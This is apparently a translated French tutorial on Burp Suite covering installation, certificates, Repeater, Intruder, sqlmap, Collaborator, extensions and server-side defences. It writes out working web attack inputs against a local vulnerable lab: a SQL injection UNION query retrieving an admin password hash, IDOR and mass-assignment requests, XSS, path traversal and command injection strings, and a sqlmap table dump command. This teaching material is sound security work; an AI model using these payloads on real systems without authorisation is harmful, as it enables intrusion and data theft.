---
title: "Burp Suite : à quoi il sert, téléchargement et premiers pas"
description: "Burp Suite expliqué simplement : à quoi il sert, s'il est gratuit, téléchargement et certificat. Puis Repeater, Intruder, payloads, extensions et défenses."
image: /burp-suite-web-application-penetration-testing.webp
draft: false
date: 2027-01-01
categories:
  - web-hacking
subcategories:
  - recon
tags:
  - burp suite
  - web fuzzing
  - web hacking
  - Web Application Security
  - Web Penetration Testing
featured: true
slug: burp-suite
keyword: burp suite
ai_label: translated
---
**Burp Suite est le programme qui permet de voir et de modifier ce que le navigateur envoie à un site.** C'est l'outil de base de ceux qui cherchent des failles dans les applications web. Ici vous l'installez, interceptez la première requête et apprenez à repérer des failles comme la SQL injection, les IDOR et d'autres erreurs avec des requêtes testées.

## À quoi sert Burp Suite ?

Burp Suite sert à contrôler la sécurité de sites, d'applications web et d'API : il se place **entre le navigateur et le site**, vous voyez chaque requête, vous la bloquez, la modifiez et regardez comment répond le serveur. Ce type de programme s'appelle un **[proxy](/fr/articles/proxy/)**. Il est développé par PortSwigger.

![Burp Suite se place entre le navigateur et le site](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtOYXZpZ2F0ZXVyIHwgQnVycCBTdWl0ZSB8IFNpdGUmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgUHJpeCA6IDEwMCZxdW90OywgJnF1b3Q7MiAmZ3Q7IDMgfCBQcml4IG1vZGlmacOpIDogMSZxdW90OywgJnF1b3Q7MyAmZ3Q7IDIgfCBSw6lwb25zZSBkdSBzZXJ2ZXVyJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFLDqXBvbnNlIMOgIGxpcmUgb3Ugw6AgbW9kaWZpZXImcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzkzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSI3NSIgeDI9IjEwMS4zMzMiIHkyPSIzODEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iMjgwIiB5MT0iNzUiIHgyPSIyODAiIHkyPSIzODEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9Ijc1IiB4Mj0iNDU4LjY2NyIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjEyMi4wNDIiIHk9Ijg5IiB3aWR0aD0iMTM3LjI0OSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIxMTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjEuIFByaXggOiAxMDA8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxMzgiIHgyPSIyNzYiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI3NS40NzgiIHk9IjE2MiIgd2lkdGg9IjE4Ny43MSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIFByaXggbW9kaWZpw6kgOiAxPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIyMTEiIHgyPSI0NTQuNjY3IiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNTIuNTU5IiB5PSIyMzUiIHdpZHRoPSIyMzMuNTQ5IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjI1NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gUsOpcG9uc2UgZHUgc2VydmV1cjwvdGV4dD4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjI4NCIgeDI9IjI4NCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMzcuMTA1NyIgeT0iMzA4IiB3aWR0aD0iMzA3LjEyMiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIzMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIFLDqXBvbnNlIMOgIGxpcmUgb3Ugw6AgbW9kaWZpZXI8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjM1NyIgeDI9IjEwNS4zMzMiIHkyPSIzNTciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPk5hdmlnYXRldXI8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkJ1cnAgU3VpdGU8L3RleHQ+CiAgPHJlY3QgeD0iMzc3LjMzMyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5TaXRlPC90ZXh0Pgo8L3N2Zz4K)

C'est utile parce qu'un site fait souvent confiance à ce qui arrive du navigateur. Un champ bloqué dans la page ne l'est pas dans la requête : avec Burp vous le modifiez et découvrez si le serveur vérifie vraiment.

| Outil | Ce qu'il fait |
| --- | --- |
| **Proxy** | Arrête, affiche et enregistre les requêtes |
| **Repeater** | Renvoie une requête modifiée à la main |
| **Intruder** | Teste automatiquement une liste de valeurs |
| **Decoder** | Traduit Base64, URL et d'autres formats |
| **Comparer** | Montre les différences entre deux réponses |
| **Sequencer** | Vérifie si les tokens sont prévisibles |
| **Scanner** | Cherche seul les vulnérabilités, dans la version payante |

## Burp Suite est-il gratuit ? Community et Professional

Oui, **Burp Suite Community Edition** est gratuite et suffit pour apprendre et faire des tests à la main. La **Professional** coûte 499 dollars, prix relevé sur le site officiel le 1er janvier 2027. L'abonnement est personnel et il existe un essai gratuit.

| Fonction | Community | Professional |
| --- | --- | --- |
| Proxy, Repeater, Decoder, Comparer | Oui | Oui |
| Intruder | Version de démonstration | Complet |
| Enregistrer le projet | Non | Oui |
| Scanner automatique | Non | Oui |
| Collaborator pour les failles aveugles | Non | Oui |
| Recherche dans tout le projet | Non | Oui |
| Extensions | Presque toutes | Toutes |

Choisissez la Professional si vous travaillez pour des clients : enregistrer le projet et utiliser Collaborator fait gagner des heures. Il existe aussi **Burp Suite DAST**, pensé pour les entreprises qui contrôlent beaucoup de sites automatiquement.

### Burp Suite Professional : clé de licence et crack

La clé de licence arrive avec l'abonnement ou l'essai gratuit. Les versions « crackées » sur GitHub et les forums sont une très mauvaise affaire : les mots de passe, les cookies et les données des clients passent par Burp, et un programme modifié peut les copier.

## Burp Suite download et installation

Pour installer Burp Suite, téléchargez-le sur **portswigger.net**. Il faut un système 64 bits et au moins 4 Go de RAM, 16 de préférence pour les gros projets.

| Système | Que faire |
| --- | --- |
| Windows | Téléchargez l'installeur, ouvrez-le et suivez les étapes |
| Mac | Choisissez Intel ou Apple Silicon. Le fichier JAR ne marche pas sur Apple Silicon |
| Linux | Téléchargez l'installeur pour votre machine, Intel ou ARM |
| Kali Linux | Installez le paquet `burpsuite` |

Sur Kali :

```bash
sudo apt update
sudo apt install burpsuite
burpsuite
```

Au premier démarrage, choisissez un projet temporaire, gardez les réglages proposés et cliquez sur **Start Burp**.

## Comment utiliser Burp Suite : la première requête

Pour commencer, vous n'avez rien à configurer : Burp a un **navigateur déjà prêt**.

1. Ouvrez **Proxy → Intercept** et cliquez sur **Open Browser**.
2. Allez sur un site de test que vous avez le droit de tester.
3. Activez **Intercept on** et rechargez la page : la requête s'arrête dans Burp.
4. Modifiez une valeur et cliquez sur **Forward** pour l'envoyer, ou sur **Drop** pour la jeter.
5. Revenez sur **Intercept off** et naviguez normalement.

En général, vous travaillerez avec l'interception désactivée. Tout reste de toute façon dans **Proxy → HTTP history** : utilisez chaque fonction du site comme un utilisateur quelconque, puis relisez les requêtes tranquillement.

### Définir le scope avant de tester

Le **scope** est la liste des sites que vous pouvez tester. Faites un clic droit sur une requête et choisissez **Add to scope**, puis filtrez l'historique pour ne voir que ceux-là. Ainsi vous n'envoyez pas par erreur une attaque à un service externe, comme celui des paiements.

## Burp Suite certificate pour Firefox et Android

Avec le navigateur de Burp, passez cette étape. Elle ne sert que si vous utilisez un autre navigateur ou un téléphone : sans le certificat de Burp, les sites HTTPS affichent une erreur.

**Firefox :**

1. Dans les paramètres réseau, mettez le proxy `127.0.0.1:8080`, y compris pour HTTPS.
2. Burp ouvert, allez sur `http://burpsuite` et téléchargez **CA Certificate**.
3. Cherchez **Certificats** dans les paramètres, ouvrez **Afficher les certificats → Autorités** et cliquez sur **Importer**.
4. Cochez « Confirmer cette AC pour identifier des sites web » et redémarrez Firefox.

**Android :** dans Burp, créez un listener accessible depuis le réseau, puis, dans les réglages Wi-Fi du téléphone, indiquez l'IP du PC comme proxy. Exportez le certificat au format DER, avec l'extension `.der`, et installez-le. À partir d'**Android 7**, beaucoup d'applications n'acceptent pas les certificats ajoutés par l'utilisateur, et certaines étapes demandent un téléphone de test avec les droits root.

> Utilisez un profil de navigateur séparé et retirez le certificat quand vous avez fini. Quelqu'un qui aurait la clé privée de votre Burp pourrait lire votre trafic.

## Repeater : trouver les failles à la main

Repeater est l'outil que vous utiliserez le plus. Depuis l'historique, appuyez sur **Ctrl+R**, modifiez une seule chose, cliquez sur **Send** et comparez la réponse. Les exemples viennent d'une application de test locale, volontairement vulnérable.

### SQL injection

Une apostrophe après le numéro casse la requête SQL, c'est-à-dire la question que le site pose à la base de données :

```http
GET /product?id=1' HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 500 Internal Server Error

OperationalError: unrecognized token: "'"
```

L'erreur montre que le texte arrive à la base de données sans contrôle. Avec `1 ORDER BY 4--`, une autre erreur apparaît, donc il y a trois colonnes. À ce stade, on demande les données d'une autre table :

```http
GET /product?id=0%20UNION%20SELECT%20NULL,username,password%20FROM%20users-- HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 200 OK

admin: 5f4dcc3b5aa765d61d8327deb882cf99
```

La réponse contient l'utilisateur admin avec le hash de son mot de passe. Dans un vrai test, arrêtez-vous dès que vous avez la preuve : inutile de télécharger tous les utilisateurs.

### IDOR : voir les données d'un autre

Alice a la commande 101. Remplacez le numéro par 102 en gardant sa session :

```http
GET /api/orders/102 HTTP/1.1
Host: 127.0.0.1:8099
```

```text
{"id": 102, "owner": "bob", "total": 9}
```

Le serveur a affiché la commande de Bob. Cette faille s'appelle **IDOR** : le site vérifie qui vous êtes, mais pas si cet objet vous appartient. Testez toujours avec deux comptes à vous.

### Mass assignment : devenir admin avec un champ en plus

La page permet de changer seulement le nom. Ajoutez à la main le champ du rôle :

```http
POST /api/me HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/json

{"name":"alice","role":"admin"}
```

```text
{"name": "alice", "role": "admin"}
```

Le serveur a enregistré tout ce qu'il a reçu. Pour trouver les noms des champs, regardez les autres réponses de l'API : elles les montrent souvent déjà.

### Autres payloads à tester dans Repeater

| Faille | Ce qu'il faut envoyer | Signal |
| --- | --- | --- |
| XSS | `<img src=x onerror=alert(1)>` | Revient identique dans la page et le navigateur l'exécute |
| Path traversal | `../../../../etc/hostname` | Vous voyez le contenu du fichier |
| Command injection | `127.0.0.1;id` | Le nom de l'utilisateur du serveur apparaît |
| CSRF | La même requête sans token | Elle est acceptée quand même |
| Contrôle d'accès | La même requête sans cookie | Vous recevez les données quand même |

Dans l'adresse, pensez à encoder espaces et symboles : sélectionnez le texte et appuyez sur **Ctrl+U**.

## Intruder : tester une liste de valeurs

Intruder répète la même requête en changeant un point, marqué avec `§`. Envoyez-lui la requête avec **Ctrl+I**.

| Type d'attaque | Fonctionnement | Quand l'utiliser |
| --- | --- | --- |
| **Sniper** | Une liste, un point à la fois | Chercher des ID, fichiers, paramètres |
| **Battering ram** | La même valeur dans tous les points | Nom d'utilisateur répété deux fois |
| **Pitchfork** | Plusieurs listes qui avancent ensemble | Paires utilisateur et mot de passe déjà connues |
| **Cluster bomb** | Toutes les combinaisons | Peu d'entrées par liste, sinon ça explose |

Exemple : trouver quels utilisateurs existent. Le point à modifier est le nom :

```http
POST /login HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/x-www-form-urlencoded

username=§admin§&password=x
```

Dans le laboratoire, un utilisateur réel obtient `Wrong password`, un nom inventé `User not found`. Attention : ici statut et longueur sont **identiques**, 200 et 14. Si vous triez seulement par longueur, vous ne voyez rien, alors utilisez **Grep - Match** sur le texte de l'erreur.

Dans la Community, Intruder est ralenti. Pour les longues listes, utilisez ffuf. Et avant de tester des mots de passe, vérifiez le blocage des comptes : quelques tentatives peuvent bloquer les vrais utilisateurs.

## Burp Suite et sqlmap ensemble

Quand une réponse vous paraît suspecte dans Repeater, enregistrez la requête dans un fichier avec **Copy to file** et passez-la à sqlmap. Elle transporte cookies et en-têtes :

```bash
sqlmap -r request.txt -p id --batch --dump -T users
```

Dans le laboratoire, il a extrait la table `users`, mais il a aussi provoqué 39 erreurs sur le serveur. Sur un site en production, demandez d'abord l'autorisation et limitez le test au paramètre suspect.

## Collaborator : les failles qui ne répondent pas

Parfois le serveur exécute votre payload sans rien afficher. **Collaborator**, uniquement dans la Professional, vous donne une adresse unique. Vous l'insérez dans la requête avec **Insert Collaborator payload** : si le serveur la contacte, vous avez la preuve.

C'est utile pour SSRF (le serveur visite une adresse que vous avez choisie), XXE et command injection aveugle. Un simple contact DNS ne suffit pas : il peut venir d'un antivirus ou d'un filtre. Regardez qui a appelé et avec quel protocole.

## Extensions Burp Suite à installer

On les trouve dans **Extensions → BApp Store**. Celles-ci fonctionnent aussi avec la Community :

| Extension | À quoi elle sert |
| --- | --- |
| **Autorize** | Rejoue chaque requête avec un utilisateur moins privilégié |
| **Param Miner** | Cherche des paramètres cachés |
| **JWT Editor** | Lit et modifie les tokens JWT |
| **Turbo Intruder** | Envoie énormément de requêtes, utile pour les race conditions |
| **Logger++** | Enregistre et filtre les requêtes de tous les outils |

Commencez par Autorize : les erreurs de permissions sont fréquentes et aucun scanner ne les repère vraiment bien.

## Le scanner de Burp Suite Professional

Depuis **Dashboard → New scan**, saisissez l'adresse et choisissez un mode. **Lightweight** dure 15 minutes au maximum et c'est un bon début. Le scanner envoie de vraies données dans les formulaires : il peut créer des commandes, envoyer des e-mails ou supprimer des contenus. Excluez ces pages et vérifiez à la main chaque résultat.

## Comment se défendre de ces attaques

Bloquer Burp ne sert à rien : cela ne change que l'outil. Ce qui compte, c'est ce que fait le serveur.

- **Contrôlez tout côté serveur** : prix, rôle et propriétaire ne se lisent jamais depuis le navigateur.
- **Utilisez des requêtes paramétrées** contre la SQL injection, et n'affichez aux utilisateurs que des erreurs génériques.
- **N'acceptez que les champs prévus** : un champ en plus doit être rejeté.
- **Donnez la même réponse** pour un utilisateur inexistant et un mot de passe faux.
- **Limitez les tentatives** de connexion et activez la vérification en deux étapes.

Dans les logs, cherchez beaucoup d'erreurs 500 venant de la même adresse, des numéros de commande demandés à la suite, et des apostrophes ou balises HTML dans les paramètres. Le nom du programme, en revanche, se falsifie facilement.

## Problèmes courants avec Burp Suite

| Problème | Cause | Solution |
| --- | --- | --- |
| Le site ne se charge pas | L'interception est active | Cliquez sur Forward ou désactivez-la |
| Erreur de certificat | Le certificat de Burp manque | Importez-le dans les autorités |
| Aucune requête dans l'historique | Le navigateur n'utilise pas le proxy | Vérifiez l'adresse et le port, ou utilisez celui de Burp |
| Port 8080 occupé | Un autre programme l'utilise | Changez le port dans les réglages du Proxy |
| Une appli du téléphone ne fonctionne pas | Elle n'accepte que son certificat | Utilisez une version de test de l'appli ou un appareil de laboratoire |
| Burp est lent | Peu de mémoire ou trop de trafic | Définissez le scope et fermez les onglets inutiles |

## Burp Suite alternative : OWASP ZAP ou Burp ?

| Programme | Choisissez-le si |
| --- | --- |
| Burp Suite Community | Vous voulez apprendre les tests à la main, avec beaucoup de guides disponibles |
| Burp Suite Professional | Vous faites des tests pour le travail |
| ZAP | Vous voulez un scanner gratuit et open source |
| Caido | Vous cherchez un proxy plus récent et léger |

Si vous débutez, prenez Burp Community : laboratoires et guides l'utilisent presque toujours. ZAP est le bon choix quand il faut un scanner sans dépenser.

## Burp Suite Academy et certification

La **[Web Security Academy](https://portswigger.net/web-security)** de PortSwigger est gratuite, avec des laboratoires pratiques dans le navigateur. Commencez par SQL injection, contrôle d'accès et XSS : Proxy et Repeater suffisent.

La certification s'appelle **Burp Suite Certified Practitioner (BSCP)**. Elle est valable cinq ans, et l'examen demande un abonnement Professional actif.

## Questions fréquentes

**Utiliser Burp Suite est-il légal ?** Oui. Il est illégal de l'utiliser sur les sites d'autrui sans autorisation écrite. Pour vous entraîner, choisissez les laboratoires gratuits.

**Burp Suite est-il un scanner de vulnérabilités ?** Oui, mais seulement dans la Professional. Dans la Community, vous trouvez les failles à la main.

**Burp Suite est-il toujours utilisé ?** Oui, c'est l'un des outils les plus utilisés pour les tests sur les applications web, et il est mis à jour souvent.

**Quelles sont les limites de Burp Suite ?** La Community n'enregistre pas les projets, la Professional est payante, et aucune des deux ne comprend seule la logique de votre site.

**Burp Suite fonctionne-t-il en ligne ?** Non, c'est un programme à installer sur l'ordinateur.

## Sources

- [PortSwigger : éditions et prix de Burp Suite](https://portswigger.net/burp/pro)
- [PortSwigger Docs : installer Burp Suite](https://portswigger.net/burp/documentation/desktop/getting-started/system-requirements)
- [PortSwigger Docs : certificat du proxy](https://portswigger.net/burp/documentation/desktop/external-browser-config/certificate)
